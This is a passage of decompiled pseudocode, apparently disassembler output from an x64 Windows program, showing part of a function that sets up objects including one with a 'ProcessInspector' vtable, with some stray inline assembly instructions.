      *(_DWORD *)v426 = *(_DWORD *)v444;
      v344 = *(_OWORD *)&v444[8];
      *(_OWORD *)&v444[8] = 0i64;
      sub_7FF61F216BD0(v444);
      LODWORD(v410) = *(_DWORD *)v426;
      BYTE4(v410) = v426[4];
      v411 = v344;
      v413 = 1;
      v333 = 1;
    }
    else
    {
      v345 = sub_7FF61F55F470(32i64);
      *(_BYTE *)(v345 + 8) = -123;
      *(_DWORD *)(v345 + 16) = -1762063649;
      *(_WORD *)(v345 + 20) = 282;
      *(_QWORD *)v345 = &unk_7FF61F993278;
      v485[8] = -123;
      *(_QWORD *)v485 = &unk_7FF61F993860;
      v485[16] = 0;
      *(_QWORD *)&v485[24] = v345;
      _AL = sub_7FF61F3E5C50(v426, v444, v485);
      v347 = *(_OWORD *)&v426[8];
      v348 = *(_OWORD *)&v426[24];
      _CL = v349 ^ 0x80;
      __asm { rcl     al, cl }
      memset(&v426[8], 0, 32);
      v411 = v347;
      v412 = v348;
      v410 = &unk_7FF61F993858;
      v413 = 0;
      *(_QWORD *)v426 = &unk_7FF61F98AA68;
      _AX = (unsigned __int16)&unk_7FF61F98AA68 - 1;
      __asm { rcl     ah, 3Ah }
      *(_QWORD *)v485 = &unk_7FF61F993860;
      if ( *(_QWORD *)&v485[24] )
        (***(void (__fastcall ****)(_QWORD, __int64))&v485[24])(*(_QWORD *)&v485[24], 1i64);
      sub_7FF61F216BD0(v444);
      v333 = 0;
    }
  }
  else
  {
    v333 = v413;
  }
  v401 = v333;
  if ( (v333 & 1) != 0 )
  {
    BYTE4(v398) = BYTE4(v410);
    LODWORD(v398) = (_DWORD)v410;
    v353 = *((_QWORD *)&v411 + 1);
    v354 = v411;
    v411 = 0i64;
    sub_7FF61F387EE0(&v410);
    *(_DWORD *)v426 = (_DWORD)v398;
    v426[4] = BYTE4(v398);
    *(_OWORD *)&v426[8] = __PAIR128__(v353, v354);
    v399 = 0i64;
    sub_7FF61F387EE0(&v398);
    *(_QWORD *)v444 = &vtable_Exens_ProcessInspector;
    *(_DWORD *)&v444[8] = *(_DWORD *)v426;
    v444[12] = v426[4];
    *(_OWORD *)&v444[16] = 0i64;
    if ( v353 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v353 + 8));
      v354 = *(_QWORD *)&v426[8];
      v355 = *(volatile signed __int32 **)&v426[16];
    }
    else
    {
      v355 = 0i64;
    }
    *(_QWORD *)&v444[16] = v354;
    *(_QWORD *)&v444[24] = v355;
    v359 = (*(__int64 (__fastcall **)(void **, __int64))off_7FF61FA4D0F0)(&off_7FF61FA4D0F0, 32i64);
    *(_QWORD *)v359 = &vtable_Exens_ProcessInspector;
    *(_DWORD *)(v359 + 8) = *(_DWORD *)&v444[8];
    *(_BYTE *)(v359 + 12) = v444[12];
    *(_QWORD *)(v359 + 16) = v354;
    *(_QWORD *)(v359 + 24) = v355;
    v361 = v405;
    *v405 = &off_7FF61FA4D0F0;
    v361[1] = v359;
    *((_BYTE *)v361 + 16) = 1;
    if ( v355 )
    {
      if ( !_InterlockedDecrement(v355 + 2) )
      {
        (**(void (__fastcall ***)(volatile signed __int32 *))v355)(v355);
        if ( !_InterlockedDecrement(v355 + 3) )
          (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v355 + 8i64))(v355);
      }
    }
  }
  else
  {
    v356 = v412;
    v412 = 0i64;
    v357 = v411;
    v411 = 0i64;
    v400 = v356;
    v398 = &unk_7FF61F993858;
    v399 = v357;
    sub_7FF61F387EE0(&v410);
    v358 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v358 + 8) = 1;
    *(_DWORD *)(v358 + 16) = 1528026707;
    *(_WORD *)(v358 + 20) = 614;
    *(_QWORD *)v358 = &unk_7FF61F98AA70;
    *(_QWORD *)v444 = v358;
    if ( *((_QWORD *)&v357 + 1) == (_QWORD)v400 )
    {
      sub_7FF61F225570(&v399, *((_QWORD *)&v357 + 1), v444);
      if ( *(_QWORD *)v444 )
        (***(void (__fastcall ****)(_QWORD, __int64))v444)(*(_QWORD *)v444, 1i64);
    }
    else
    {
      **((_QWORD **)&v357 + 1) = v358;
      *((_QWORD *)&v399 + 1) = *((_QWORD *)&v357 + 1) + 8i64;
    }
    *(_QWORD *)v444 = &unk_7FF61F993670;
    v362 = v400;
    __rdtsc();
    v400 = 0i64;
    v363 = v399;
    v399 = 0i64;
    *(_OWORD *)&v444[16] = v363;
    *(_OWORD *)&v444[32] = v362;
    *(_QWORD *)&v444[8] = &unk_7FF61F993858;
    v355 = (volatile signed __int32 *)&off_7FF61FA4D0F0;
    v364 = (*(__int64 (__fastcall **)(void **, __int64))off_7FF61FA4D0F0)(&off_7FF61FA4D0F0, 48i64);
    *(_QWORD *)v364 = &unk_7FF61F993670;
    *(_OWORD *)(v364 + 16) = v363;
    *(_QWORD *)(v364 + 32) = v362;
    *(_QWORD *)(v364 + 8) = &unk_7FF61F993858;
    *(_QWORD *)(v364 + 40) = *((_QWORD *)&v362 + 1);
    v365 = v405;
    *v405 = &off_7FF61FA4D0F0;
    v365[1] = v364;
    *((_BYTE *)v365 + 16) = 0;
    sub_7FF61F387EE0(&v398);
  }
  result = v405;
  _DI = v360 + (_WORD)v355;
  __asm { rcr     di, 0A0h }
  return result;
}
